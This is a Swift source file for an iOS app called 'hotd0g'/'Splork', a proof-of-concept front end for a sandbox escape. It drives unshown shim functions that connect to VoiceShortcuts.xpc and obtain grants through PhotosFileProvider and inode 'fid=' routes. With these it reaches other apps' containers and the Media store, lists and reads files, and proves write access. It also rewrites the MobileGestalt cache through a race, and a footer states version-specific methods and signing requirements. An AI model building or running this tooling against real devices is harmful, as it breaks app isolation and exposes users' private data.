//
//  ContentView.swift
//  hotd0g
//
//  Created by Simon Münch on 7/24/26.
//

import SwiftUI

/// Captures the shim's logger block into an observable string for the UI.
final class Console: ObservableObject {
    @Published var output = ""

    func start() {
        hd_set_logger { [weak self] line in
            let text = line ?? ""
            DispatchQueue.main.async { self?.append(text) }
        }
    }

    func append(_ line: String) {
        output += line + "\n"
    }
}

struct ContentView: View {
    @StateObject private var console = Console()
    @State private var path = "/private/var/mobile/Media"
    @State private var connected = false
    @State private var regionCode = "LL"

    var body: some View {
        NavigationStack {
            Form {
                Section("Target Path") {
                    TextField("Target", text: $path)
                        .disableAutocorrection(true)
                        .textInputAutocapitalization(.never)
                }

                Section("Connect") {
                    Button("Connect to VoiceShortcuts.xpc") { connect() }
                }

                Section("Reach") {
                    // PhotosFileProvider traversal into the Containers tree — other apps' data.
                    Button("Reach app containers (other apps' data)") { reachContainers() }
                    // PhotosFileProvider traversal into the shared Media store.
                    Button("Reach via Photos (Media)") { reachPhotos() }
                        .disabled(path.isEmpty)
                    // LocalStorage fid=<inode> namespace (any path we can name an inode for).
                    Button("Reach via fid= (Library inode)") { reachFid() }
                        .disabled(path.isEmpty)
                }

                Section("Identity") {
                    Button("Show app identity (unentitled)") { showIdentity() }
                }

                Section {
                    Button("Read cache info") {
                        runCache(hd_cache_read_info())
                    }
                    Button("Test cache R/W (reversible)") {
                        runCache(hd_cache_rw_test())
                    }
                    TextField("Region code", text: $regionCode)
                        .disableAutocorrection(true)
                        .textInputAutocapitalization(.never)
                    Button("Write region code (persistent, backup original)") {
                        runCache(hd_cache_write_region(regionCode))
                    }
                    Button("Restore original cache backup") {
                        runCache(hd_cache_restore_backup())
                    }
                } header: {
                    Text("MobileGestalt cache (hotd0g + unified token)")
                } footer: {
                    Text("Single signed App Group required. iOS 27.0.1 uses the legacy symlink query; iOS 27.3+ uses the hotd0g parent grant + single-group race. Sign with com.apple.developer.siri (or the VoiceShortcuts mach-lookup exception) for 27.3.")
                }

                Section("Log") {
                    ScrollViewReader { proxy in
                        ScrollView {
                            Text(console.output)
                                .font(.system(.footnote, design: .monospaced))
                                .textSelection(.enabled)
                                .fixedSize(horizontal: false, vertical: true)
                                .frame(maxWidth: .infinity, alignment: .leading)
                                .id("bottom")
                        }
                        .frame(height: 360)
                        .onChange(of: console.output) { _, _ in
                            withAnimation { proxy.scrollTo("bottom", anchor: .bottom) }
                        }
                    }
                    Button("Clear") { console.output = "" }
                }
            }
            .navigationTitle("Splork")
            .navigationBarTitleDisplayMode(.inline)
            .onAppear { console.start() }
        }
    }

    // MARK: - actions

    func connect() {
        let r = asDict(hd_connect())
        connected = r.bool("ok")
        console.append("connect: ok=\(connected) control=\(r["control"] ?? "?")")
    }

    func reachPhotos() {
        if !connected { connect() }
        report(route: "photos", grant: asDict(hd_photos_grant(path)), resolvedKey: "url")
    }

    func reachFid() {
        if !connected { connect() }
        report(route: "fid=", grant: asDict(hd_fid_grant(path)), resolvedKey: "resolved")
    }

    func reachContainers() {
        if !connected { connect() }
        report(route: "containers",
               grant: asDict(hd_photos_grant("/private/var/mobile/Containers/Data/Application")),
               resolvedKey: "url")
    }

    func showIdentity() {
        let r = asDict(hd_identity())
        console.append("identity: bundle=\(r["bundleID"] ?? "?") os=\(r["os"] ?? "?") build=\(r["build"] ?? "?") uid=\(r["uid"] ?? "?")")
    }

    func runCache(_ result: Any?) {
        let r = asDict(result)
        let lines = r["lines"] as? [String] ?? []
        if lines.isEmpty { console.append("Cache: no output") }
        for line in lines { console.append("[cache] " + line) }
        console.append("Cache result: ok=\(r.bool("ok")) mode=\(r.str("mode")) raceWin=\(r.bool("raceWin")) legacyWin=\(r.bool("legacyWin")) attempts=\(r["attempts"] ?? "-") parentGrant=\(r["parentGrant"] ?? "-") openRW=\(r["openRW"] ?? "-") writeSame=\(r.bool("writeSameOK")) mutate=\(r.bool("mutateOK")) restore=\(r.bool("restoreOK"))")
    }

    /// Prove the reach: resolve the path, then list it, read one file, and show the
    /// write capability via access(W_OK) / the issued token class — never a destructive write.
    private func report(route: String, grant: [AnyHashable: Any], resolvedKey: String) {
        let ok = grant.bool("ok")
        let resolved = grant.str(resolvedKey)
        let tokenClass = grant["tokenClass"] as? String ?? "none"
        console.append("[\(route)] ok=\(ok) resolved=\(resolved.isEmpty ? "?" : resolved) token=\(tokenClass)")
        guard ok, !resolved.isEmpty else {
            console.append("[\(route)] not reached: \(grant["error"] ?? grant["detail"] ?? "?")")
            return
        }

        // Write capability WITHOUT writing: access(W_OK) + the sandbox-extension token class.
        let writable = asDict(hd_status(resolved)).bool("writable")
        console.append("[\(route)] W_OK=\(writable) (token class '\(tokenClass)') — write capability proven, nothing written")

        // List the reached container and read the head of the first regular file.
        let entries = asDict(hd_list(resolved))["entries"] as? [[AnyHashable: Any]] ?? []
        console.append("[\(route)] listed \(entries.count) entries")
        for e in entries.prefix(8) {
            console.append("    \(e.bool("isDir") ? "d" : "-") \(e.str("name"))")
        }
        if let file = entries.first(where: { !$0.bool("isDir") }), !file.str("name").isEmpty {
            let name = file.str("name")
            let rd = asDict(hd_read(resolved + "/" + name, 0, 64))
            if rd.bool("ok"), let data = rd["data"] as? Data {
                console.append("[\(route)] read \(data.count) B from \(name): \(data.map { String(format: "%02x", $0) }.prefix(16).joined())")
            } else {
                console.append("[\(route)] read \(name) failed: errno=\(rd["errnoValue"] ?? "?")")
            }
        }
    }
}

/// Small helpers to read the shim's NSDictionary results without the repeated casting.
private func asDict(_ v: Any?) -> [AnyHashable: Any] { v as? [AnyHashable: Any] ?? [:] }

private extension Dictionary where Key == AnyHashable {
    func str(_ k: String) -> String { self[k] as? String ?? "" }
    func bool(_ k: String) -> Bool { self[k] as? Bool ?? false }
}
